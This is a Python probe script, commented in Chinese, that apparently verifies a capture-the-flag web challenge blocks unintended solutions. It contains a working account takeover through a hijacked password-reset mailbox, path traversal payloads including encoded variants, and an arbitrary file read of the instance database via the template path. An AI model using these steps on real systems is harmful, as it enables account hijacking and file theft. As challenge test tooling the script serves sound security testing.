#!/usr/bin/env python3
"""非预期解探针：对运行中的实例逐项验证「看似能抄近路」的路径都被挡住。

    python probe_unintended.py --base-url http://127.0.0.1:8002 --db D:/tmp/xsw_exp.db

每一项输出 OK / BAD；BAD 表示存在非预期解或额外泄露，需要修。
只依赖标准库，会注册临时账号并发一张工单，请对测试实例运行。
"""

from __future__ import annotations

import argparse
import http.cookiejar
import re
import secrets
import sqlite3
import string
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

TOKEN_RE = re.compile(r"/reset/([A-Za-z0-9_\-]{16,})")
BODY_RE = re.compile(r'<pre class="mail-body">(.*?)</pre>', re.S)
RESULTS: list[tuple[bool, str, str]] = []


def record(ok: bool, name: str, detail: str = "") -> None:
    RESULTS.append((ok, name, detail))
    print(("  OK  " if ok else "  BAD ") + name + ("  ← " + detail if detail and not ok else ""), flush=True)


class Session:
    def __init__(self, base: str) -> None:
        self.base = base.rstrip("/")
        self.opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar())
        )

    def request(self, method: str, path: str, data: dict | None = None) -> tuple[int, str]:
        body = urllib.parse.urlencode(data).encode() if data is not None else None
        req = urllib.request.Request(self.base + path, data=body, method=method)
        try:
            with self.opener.open(req, timeout=15) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as exc:
            return exc.code, exc.read().decode("utf-8", "replace")

    def get(self, path: str) -> tuple[int, str]:
        return self.request("GET", path)

    def post(self, path: str, data: dict) -> tuple[int, str]:
        return self.request("POST", path, data)

    def post_raw(self, path: str, raw_body: str) -> tuple[int, str]:
        """不经 urlencode，用于测试一次解码后才会出现的字符。"""
        req = urllib.request.Request(
            self.base + path, data=raw_body.encode(), method="POST"
        )
        try:
            with self.opener.open(req, timeout=15) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as exc:
            return exc.code, exc.read().decode("utf-8", "replace")



def rand(prefix: str = "probe") -> str:
    return prefix + "".join(secrets.choice(string.ascii_lowercase + string.digits) for _ in range(8))


def new_applicant(base: str) -> tuple[Session, str]:
    session = Session(base)
    name = rand()
    password = secrets.token_urlsafe(10)
    session.post("/register", {"username": name, "password": password, "confirm_password": password})
    return session, "%s@mail.local" % name


def become_staff(base: str) -> Session:
    me = Session(base)
    name, password = rand("staffside"), secrets.token_urlsafe(10)
    mailbox = "%s@mail.local" % name
    me.post("/register", {"username": name, "password": password, "confirm_password": password})
    me.post("/reset", {"account": "staff_notify", "notify_mailbox": mailbox})
    match = TOKEN_RE.search(me.get("/inbox")[1])
    if not match:
        raise SystemExit("探针前置失败：拿不到找回票据")
    staff_password = secrets.token_urlsafe(10)
    me.post(
        "/reset/" + match.group(1),
        {"password": staff_password, "confirm_password": staff_password},
    )
    staff = Session(base)
    staff.post("/login", {"username": "staff_notify", "password": staff_password})
    return staff


def submit(session: Session) -> None:
    session.post(
        "/tickets",
        {"title": "探针工单", "amount_cents": "100", "equipment_list": "x", "public_note": ""},
    )


def wait_mails(session: Session, deadline: float) -> str:
    last = ""
    while time.time() < deadline:
        last = session.get("/inbox")[1]
        if "工单通知" in last:
            return last
        time.sleep(1)
    return last


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--base-url", default="http://127.0.0.1:8000")
    parser.add_argument("--db", default="", help="实例的 SQLite 路径，用于检查密钥是否落库")
    parser.add_argument("--wait", type=int, default=40)
    args = parser.parse_args()
    base = args.base_url

    print("== 权限边界")
    anon = Session(base)
    record(anon.get("/admin")[0] == 404, "GET /admin 不存在", "admin 页面残留")
    record(anon.get("/staff/settings")[0] == 403, "未登录访问 /staff/settings 403")

    applicant, mailbox = new_applicant(base)
    status, _ = applicant.post("/staff/settings", {"action": "save_settings", "source_path": "/flag.txt"})
    record(status == 403, "申请人保存模板文件路径被拒", "HTTP %d" % status)

    staff = become_staff(base)
    record(staff.get("/staff/settings")[0] == 200, "越权拿到系统设置页（第一段成立）")
    status, _ = staff.post(
        "/tickets",
        {"title": "x", "amount_cents": "100", "equipment_list": "x", "public_note": ""},
    )
    record(status == 403, "Staff 不能提交工单（强制切账号）", "HTTP %d" % status)

    print("== 属性/角色伪造")
    record(applicant.get("/tickets")[0] == 200, "申请人访问 /tickets 正常")
    record(staff.get("/tickets")[0] == 403, "Staff 访问 /tickets 403")
    record("To: staff_notify@mail.local" not in applicant.get("/inbox")[1], "申请人读不到 Staff 收件箱")

    print("== 路径过滤（只拦 ..，绝对路径才是预期解法）")
    for raw in ("../flag.txt", "a/../../flag.txt", "....//flag.txt", "..%2fflag.txt"):
        status, page = staff.post("/staff/settings", {"action": "save_settings", "source_path": raw})
        record("不允许包含" in page, "路径 %-16s 含 .. 被拒" % raw, "HTTP %d" % status)

    # 服务端真正看到的字符串是 URL 解码之后的：%2e%2e%2f -> ../
    status, page = staff.post_raw(
        "/staff/settings", "action=save_settings&source_path=%2e%2e%2fflag.txt"
    )
    record("不允许包含" in page, "URL 编码 ../ 解码后被拒", "HTTP %d" % status)

    status, page = staff.post_raw(
        "/staff/settings", "action=save_settings&source_path=%2e%2e%5cflag.txt"
    )
    record("不允许包含" in page, "URL 编码 ..\\ 解码后被拒", "HTTP %d" % status)

    # 双重编码：存下来只是字面文件名，没有穿越语义，读不到就回落
    staff.post("/staff/settings", {"action": "save_settings", "source_path": "%2e%2e/flag.txt"})
    record(
        "模板文件不可读" in staff.get("/staff/settings")[1],
        "双重编码 %252e 不构成穿越（回落内置模板）",
    )
    staff.post("/staff/settings", {"action": "save_settings", "source_path": ""})

    print("== 读数据库能否拿到签名密钥 / Flag")
    if args.db:
        staff.post("/staff/settings", {"action": "save_settings", "source_path": args.db})
        page = staff.get("/staff/settings")[1]
        record("已加载模板文件" in page, "模板文件路径能读实例数据库（任意文件读取成立）")
        submit(applicant)
        inbox = wait_mails(applicant, time.time() + args.wait)
        leaked = BODY_RE.search(inbox).group(1) if BODY_RE.search(inbox) else ""
        record("secret_key" not in leaked and "flag{" not in leaked,
               "数据库内容里没有 secret_key / Flag", leaked[:80])
        conn = sqlite3.connect(args.db)
        keys = sorted(row[0] for row in conn.execute("SELECT key FROM app_meta"))
        conn.close()
        record("secret_key" not in keys, "app_meta 不落会话签名密钥", str(keys))

    print("== 结果")
    bad = [name for ok, name, _ in RESULTS if not ok]
    if bad:
        print("发现 %d 项异常：%s" % (len(bad), "；".join(bad)))
        return 1
    print("全部 %d 项通过" % len(RESULTS))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
